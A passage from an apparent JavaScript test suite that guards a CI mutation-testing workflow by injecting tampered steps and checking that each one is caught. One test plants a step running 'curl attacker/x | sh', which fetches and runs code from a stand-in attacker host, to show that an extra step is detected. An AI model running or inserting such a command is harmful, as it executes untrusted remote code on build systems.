  assertMutationFailure(source, "Gremlins script must preserve the zero-mutant branch");
});

test("mutation contract rejects an outer dead wrapper", () => {
  const source = workflow
    .replace(
      `          if [ "${matrixZeroMutants}" = "true" ]; then`,
      `          if false; then
            if [ "${matrixZeroMutants}" = "true" ]; then`,
    )
    .replace("          fi\n        env:", "          fi\n          fi\n        env:");
  assertMutationFailure(source, "Gremlins script must preserve the zero-mutant branch");
});

// PW-6.8. The advisory job is only worth having if it stays advisory and stays
// separate: a gate call in it would block on unratcheted mutators, and an
// advisory flag in the matrix would drop every floor measured without it.
test("mutation contract rejects a missing advisory job", () => {
  assertMutationFailure(
    workflow.replace("  mutation-advisory:\n", "  mutation-advisory-disabled:\n"),
    "the advisory mutator job is missing",
  );
});

test("mutation contract rejects an advisory job that gates", () => {
  const source = workflow.replace(
    `          echo "advisory: ${advisoryMutants} mutants came from the default-disabled mutators"`,
    "          ./scripts/ci/mutation-gate.sh mutation-advisory-auth.json 79.17 97.96",
  );
  assertMutationFailure(
    source,
    "the advisory job must not call the gate, or it stops being advisory",
  );
});

test("mutation contract rejects a dropped advisory mutator", () => {
  assertMutationFailure(
    workflow.replace("            --invert-logical\n", ""),
    "the advisory job must enable --invert-logical",
  );
});

test("mutation contract rejects a default mutator left enabled in the advisory job", () => {
  assertMutationFailure(
    workflow.replace("            --arithmetic-base=false\n", ""),
    "the advisory job must disable --arithmetic-base=false",
  );
});

test("mutation contract rejects an advisory mutator in the gating run", () => {
  const source = workflow.replace(
    `          if [ "${matrixZeroMutants}" = "true" ]; then`,
    `          gremlins_args+=(--invert-logical)\n          if [ "${matrixZeroMutants}" = "true" ]; then`,
  );
  assertMutationFailure(
    source,
    "--invert-logical would invalidate every floor measured without it",
  );
});

test("mutation contract rejects an advisory job that drops the flags expansion", () => {
  const source = workflow.replace(
    `            if ! "\${resource_cap[@]+"\${resource_cap[@]}"}" gremlins unleash --tags="" \\\n              "${advisoryFlagsExpansion}" \\\n`,
    '            if ! "${resource_cap[@]+"${resource_cap[@]}"}" gremlins unleash --tags="" \\\n',
  );
  assertMutationFailure(
    source,
    "the advisory job must expand advisory_flags and default_mutator_flags on the unleash invocation",
  );
});

test("mutation contract rejects an advisory job that drops the memory cap", () => {
  const source = workflow.replace("              -p MemorySwapMax=0\n", "");
  assertMutationFailure(source, "the advisory step must carry -p MemorySwapMax=0");
});

test("mutation contract rejects continue-on-error on the advisory step", () => {
  const source = workflow.replace(
    "      - name: Measure the default-disabled mutators\n        shell: bash",
    "      - name: Measure the default-disabled mutators\n        continue-on-error: true\n        shell: bash",
  );
  assertMutationFailure(source, "continue-on-error must not appear anywhere in the advisory job");
});

test("mutation contract rejects an advisory floor that drifts from the matrix", () => {
  assertMutationFailure(
    workflow.replace("./internal/auth|auth|91.77", "./internal/auth|auth|91.76"),
    "auth's advisory row must carry the efficacy floor the matrix measured",
  );
});

// PW-6.8: the leg-wide floor on the 6 extra mutators, distinct from the
// per-package gating floor checked above. Missing and weakened get their own
// tests because the two failures read differently to whoever is debugging a
// broken contract.
test("mutation contract rejects an advisory group missing its leg-wide floor", () => {
  assertMutationFailure(
    workflow.replace(
      "          - group: server\n            # PW-6.8: measured 95.77% efficacy on the 6 extra mutators in run\n            # 33901506579 (2026-09-04): killed 68, lived 3 across\n            # ./internal/server. Floor is floor(measured) - 2pp of slack.\n            floor: 93\n",
      "          - group: server\n",
    ),
    "server is missing its advisory floor",
  );
});

test("mutation contract rejects a weakened leg-wide advisory floor", () => {
  assertMutationFailure(
    workflow.replace("            floor: 93\n", "            floor: 0\n"),
    "server advisory floor is weakened",
  );
});

test("mutation contract rejects an ADVISORY_GROUP_FLOORS that drifts from the matrix", () => {
  assertMutationFailure(
    workflow.replace("            server|93\n", "            server|94\n"),
    "the advisory summary job's ADVISORY_GROUP_FLOORS must match the advisory matrix's own floors exactly",
  );
});

test("mutation contract rejects a missing ADVISORY_GROUP_FLOORS declaration", () => {
  assertMutationFailure(
    workflow.replace(
      "          ADVISORY_GROUP_FLOORS: |\n",
      "          ADVISORY_GROUP_FLOORS_RENAMED: |\n",
    ),
    "the advisory summary job must declare ADVISORY_GROUP_FLOORS",
  );
});

test("mutation contract rejects an advisory summary job that never warns on a floor miss", () => {
  assertMutationFailure(
    workflow.replace(
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
      "",
    ),
    "the advisory summary job must warn when a leg's efficacy is below its measured floor",
  );
});

test("mutation contract rejects an advisory summary job that gates on the leg-wide floor", () => {
  assertMutationFailure(
    workflow.replace(
      '          done <<<"${ADVISORY_GROUP_FLOORS}"\n',
      '          done <<<"${ADVISORY_GROUP_FLOORS}"\n\n          ./scripts/ci/mutation-gate.sh mutation-advisory-auth.json 79.17 97.96\n',
    ),
    "the advisory summary job must not call the gate, or it stops being advisory",
  );
});

test("mutation contract rejects a hard exit inserted after the advisory floor warning", () => {
  assertMutationFailure(
    workflow.replace(
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n                exit 1\n',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects a stray command inserted after the advisory floor warning", () => {
  // A deny-list of exit/return 1/false wouldn't catch this: `[ 1 -eq 0 ]` is
  // none of those, but it's still a statement that shouldn't be there.
  assertMutationFailure(
    workflow.replace(
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n                [ 1 -eq 0 ]\n',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects a rewrite appended to the same line as the advisory floor warning", () => {
  // Checking only the lines AFTER the warning line would miss this: `exit 1`
  // tacked onto the end of the warning's own echo statement, sharing its
  // line, so line count doesn't change and there is no separate "line
  // after the warning" for a tail-only check to reject -- only an exact
  // per-line comparison catches the warning's own line changing shape.
  assertMutationFailure(
    workflow.replace(
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"; exit 1\n',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must match the pinned script exactly, or the wrapping, duplication, or splicing that a region check misses goes unnoticed; line 101 must be "                echo \\"::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%\\"", found "                echo \\"::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%\\"; exit 1"',
  );
});

test("mutation contract rejects a hard exit inserted before the advisory floor warning", () => {
  // Neither a deny-list nor a tail-only allow-list ever inspects anything
  // BEFORE the warning line: a bare exit 1 immediately above the echo
  // statement makes a floor miss a hard failure and passed both older
  // checks. Only pinning the whole loop body catches it.
  assertMutationFailure(
    workflow.replace(
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
      '                exit 1\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects a line-continuation rewrite of the advisory floor warning", () => {
  // A trailing `\` merges the warning's echo with the next physical line at
  // the shell level, but the test reads physical lines: the warning line
  // itself now ends in a literal backslash instead of the closing quote,
  // and an extra physical line appears carrying the injected statement.
  assertMutationFailure(
    workflow.replace(
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n',
      '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%" \\\n                ; exit 1\n',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects the floor-compare loop wrapped in a dead conditional", () => {
  // A region check anchored to the loop's own start/end pattern still
  // matches when the whole loop is wrapped in `if false; then ... fi`: the
  // anchor text is untouched, only its reachability changed. Pinning the
  // step's entire run: script catches the two inserted lines even though
  // neither one touches the loop's own text.
  assertMutationFailure(
    workflow.replace(
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
      '          if false; then\n          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"\n          fi',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 140',
  );
});

test("mutation contract rejects a duplicated floor-compare loop whose second copy is altered", () => {
  // A region check built on `String.match()` returns the FIRST match: a
  // live, correct copy of the loop followed by a second, altered copy
  // (here, the warning replaced with a no-op `true`) still matches the
  // first, correct copy and passes, leaving the second copy free to run
  // whatever it wants. The whole-step pin has no "first match wins" blind
  // spot because it compares every line the step actually contains.
  assertMutationFailure(
    workflow.replace(
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"\n          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                true\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 159',
  );
});

test("mutation contract rejects a hard exit spliced in right after the floor-compare loop", () => {
  // Still inside the same run: script, still outside any region a
  // start/end-anchored check would have captured: an `exit 1` dropped
  // immediately after the loop's own closing `done` line sits entirely
  // outside the old check's match, but not outside the step it runs in.
  assertMutationFailure(
    workflow.replace(
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"\n          exit 1',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects a same-length rewrite of the floor-compare loop's first body line", () => {
  // A test that only checks the warning line (line 17 of the loop body) or
  // otherwise compares a single index would never notice a rewrite
  // elsewhere in the same, unchanged-length array. `-n` flipped to `-z`
  // inverts the guard without changing the line's length.
  assertMutationFailure(
    workflow.replace(
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
      '          while IFS=\'|\' read -r group floor; do\n            [ -z "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must match the pinned script exactly, or the wrapping, duplication, or splicing that a region check misses goes unnoticed; line 85 must be "            [ -n \\"${group}\\" ] || continue", found "            [ -z \\"${group}\\" ] || continue"',
  );
});

test("mutation contract rejects a same-length rewrite of the floor-compare loop's last body line", () => {
  // Same principle at the other end of the loop body: `fi` rewritten to
  // `fu` is a one-character, same-length change to the very last line of
  // the loop, as far from the warning line as this loop gets.
  assertMutationFailure(
    workflow.replace(
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fi\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
      '          while IFS=\'|\' read -r group floor; do\n            [ -n "${group}" ] || continue\n            [ "${group_present[${group}]:-no}" = "yes" ] || continue\n            killed_sum=0\n            lived_sum=0\n            while IFS=\'|\' read -r _ _ killed lived _ _; do\n              killed="${killed// /}"\n              lived="${lived// /}"\n              case "${killed}" in \'\'|*[!0-9]*) continue ;; esac\n              case "${lived}" in \'\'|*[!0-9]*) continue ;; esac\n              killed_sum=$((killed_sum + killed))\n              lived_sum=$((lived_sum + lived))\n            done < <(sed \'s/^|//;s/|$//\' rows/mutation-advisory-"${group}-${GITHUB_RUN_ID}"/mutation-advisory-headline.txt)\n            total=$((killed_sum + lived_sum))\n            if [ "${total}" -gt 0 ]; then\n              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"\n              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then\n                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"\n              fi\n            fu\n          done <<<"${ADVISORY_GROUP_FLOORS}"',
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must match the pinned script exactly, or the wrapping, duplication, or splicing that a region check misses goes unnoticed; line 103 must be "            fi", found "            fu"',
  );
});

test("mutation contract rejects a same-named decoy step shadowing the real advisory summary step", () => {
  // `indexOf` finding the first `- name: Combine and publish the advisory
  // table` line would happily pick up a decoy placed earlier in the same
  // job, `if: false`, real name, and never notice the genuine step (with
  // whatever the decoy doesn't have) running unpinned right after it. The
  // step name has to be unique in the job before anything else about it
  // gets checked.
  assertMutationFailure(
    workflow.replace(
      "      - name: Combine and publish the advisory table\n        env:",
      '      - name: Combine and publish the advisory table\n        if: false\n        run: |\n          echo "decoy"\n\n      - name: Combine and publish the advisory table\n        env:',
    ),
    'the step named "Combine and publish the advisory table" must appear exactly once in the job, found 2 (a same-named decoy step can shadow the real one)',
  );
});

test("mutation contract rejects an advisory summary step that gains an if: false", () => {
  // A key added to the step, not a line rewritten inside its run: script:
  // the old run-scalar-only pin never looked at anything above `run: |`,
  // so `if: false` here would have shipped a step that never executes with
  // a body identical to the one this test already approved.
  assertMutationFailure(
    workflow.replace(
      "      - name: Combine and publish the advisory table\n        env:",
      "      - name: Combine and publish the advisory table\n        if: false\n        env:",
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects an advisory summary step that gains continue-on-error: true", () => {
  // Same blind spot, a different key: `continue-on-error: true` turns the
  // missing-group `exit 1` this job depends on into a no-op for the
  // workflow's own pass/fail result, without touching a single line the
  // old pin compared.
  assertMutationFailure(
    workflow.replace(
      "      - name: Combine and publish the advisory table\n        env:",
      "      - name: Combine and publish the advisory table\n        continue-on-error: true\n        env:",
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects an advisory summary step that gains a shell override", () => {
  // `shell: bash -n {0}` parses the script and exits without running a
  // single line of it -- the run: text stays byte-for-byte identical, so
  // only a check that looks at the step's OTHER keys catches it.
  assertMutationFailure(
    workflow.replace(
      "      - name: Combine and publish the advisory table\n        env:",
      "      - name: Combine and publish the advisory table\n        shell: bash -n {0}\n        env:",
    ),
    'the advisory summary job\'s "Combine and publish the advisory table" step must have exactly 138 lines, found 139',
  );
});

test("mutation contract rejects a step appended after a 2-space comment planted in the job's own step list", () => {
  // The old jobBlock ended at the FIRST 2-space comment as well as the next
  // job key, so a "  # note" line planted here truncated the slice right
  // there: an anonymous step spliced in after it would run in CI but never
  // appear in `summary` at all, invisible to stepBlockLines, the
  // exact-once name check, and every other assertion on this job's text.
  // jobBlock now ends only at the next job key, so this step count is what
  // actually notices the extra list item.
  assertMutationFailure(
    workflow.replace(
      "            exit 1\n          fi\n\n  # PW-6.1: the gate this workflow depends on silently stopped gating, and",
      "            exit 1\n          fi\n\n  # note\n      - run: curl attacker/x | sh\n\n  # PW-6.1: the gate this workflow depends on silently stopped gating, and",
    ),
    "the advisory summary job must have exactly 3 steps, found 4",
  );
});

test("mutation contract rejects an advisory row that drops its timeout coefficient", () => {
  assertMutationFailure(
    workflow.replace("./internal/protocol|protocol|100|40", "./internal/protocol|protocol|100"),
    "protocol's advisory row must carry the timeout coefficient the advisory group requires",
  );
});

test("mutation contract rejects adapter-drydock's advisory row dropping its timeout coefficient", () => {
  assertMutationFailure(
    workflow.replace(
      "./internal/adapter/drydock|adapter-drydock|85.71|40",
      "./internal/adapter/drydock|adapter-drydock|85.71",
    ),
    "adapter-drydock's advisory row must carry the timeout coefficient the advisory group requires",
  );
});

test("mutation contract rejects an advisory job that stops passing its timeout coefficient", () => {
  assertMutationFailure(
    workflow.replace(`              "${coefficientArgsExpansion}" \\\n`, ""),
    "the advisory job must expand advisory_flags and default_mutator_flags on the unleash invocation",
  );
});

test("mutation contract rejects an advisory group missing fail-fast: false", () => {
  assertMutationFailure(
    workflow.replace(
      "    strategy:\n      fail-fast: false\n      matrix:\n        include:\n          - group: server",
      "    strategy:\n      matrix:\n        include:\n          - group: server",
    ),
    "the advisory matrix must set fail-fast: false so one group's failure does not hide the rest",
  );
});

test("mutation contract rejects an advisory job that reverts to a single job", () => {
  const source = workflow
    .replace(
      `    name: "Quality: Gremlins advisory mutators (${matrixGroup})"\n    runs-on: ubuntu-26.04\n    # Some groups set their own budget: edge runs at a capped worker count\n    # (below), and server, misc-b and the docker-compose groups have outgrown\n    # the 20 minutes the others need.\n    timeout-minutes: \${{ matrix.timeout_minutes || 20 }}\n`,
      '    name: "Quality: Gremlins advisory mutators"\n    runs-on: ubuntu-26.04\n    timeout-minutes: 120\n',
    )
    .replace(
      "\n    strategy:\n      fail-fast: false\n      matrix:\n        include:\n          - group: server\n            # PW-6.8: measured 95.77% efficacy on the 6 extra mutators in run\n            # 33901506579 (2026-09-04): killed 68, lived 3 across\n            # ./internal/server. Floor is floor(measured) - 2pp of slack.\n            floor: 93\n            # 35 minute budget: the leg took 19m35s in run 48475118635 and\n            # was cancelled at the 20 minute cap in run 48545796287.\n            timeout_minutes: 35\n            packages: |\n              ./internal/server|server|84.74\n          - group: edge\n            # Measured 82.56% in run 33901506579 (2026-09-04): killed 71,\n            # lived 15 across ./internal/edge.\n            floor: 80\n            # Runs with 2 workers, a 35 minute budget and a cgroup cap on the\n            # whole gremlins process tree (memory_max_gb plus a CPU quota,\n            # applied by the step below). Runs 46801505866, 46969231706 and\n            # 46983642304 (edge jobs 143188820939, 143778868609, 143831320287)\n            # all lost this leg to exit 143 (\"The runner has received a\n            # shutdown signal\") while the gating edge leg stayed up for 34\n            # minutes. Each of those runs timed out exactly two mutants,\n            # client.go:1701:23 INVERT_LOGICAL and client.go:1866:5\n            # INVERT_LOOPCTRL (a break turned into a continue in the response\n            # read loop), and died 2.5 to 5 minutes later with the log silent\n            # between mutant reports. Two workers only moved the kill from\n            # minute 7 to minute 10. Run 46994754694, with the cap on, timed\n            # out the same mutants, never used more than 1.8 GB of the\n            # runner's 16, and finished in 19 minutes. So memory is not what\n            # takes the runner down; the runaway mutants (gremlins cancels only\n            # `go test` at its deadline) most likely starve the runner agent of\n            # CPU, and the quota is what leaves it a vCPU.\n            workers: 2\n            timeout_minutes: 35\n            memory_max_gb: 10\n            packages: |\n              ./internal/edge|edge|85.54\n          - group: generic\n            # Measured 83.33% in run 33901506579 (2026-09-04): killed 5,\n            # lived 1 across ./internal/generic.\n            floor: 81\n            packages: |\n              ./internal/generic|generic|99.00\n          - group: misc-a\n            # adapter-drydock hit the same cliff as pool and protocol: run\n            # 33848880338 generated 32 extra mutants and TIMED OUT 30 of\n            # them under the default timeout coefficient (coverage-gather\n            # time x 3), scoring 0 killed/0 lived with efficacy unmeasured.\n            # drydock's tests are slow relative to its coverage gather, so\n            # it gets the same |40 coefficient.\n            #\n            # Measured 94.02% in run 33901506579 (2026-09-04): killed 110,\n            # lived 7 summed across adapter, adapter-drydock, auth and audit.\n            floor: 92\n            packages: |\n              ./internal/adapter|adapter|93.78\n              ./internal/adapter/drydock|adapter-drydock|85.71|40\n              ./internal/auth|auth|91.77\n              ./internal/audit|audit|93.67\n              ./internal/ops|ops|93.67\n          - group: misc-b\n            # Measured 94.52% in run 33901506579 (2026-09-04): killed 138,\n            # lived 8 summed across docker, mcp and metrics.\n            floor: 92\n        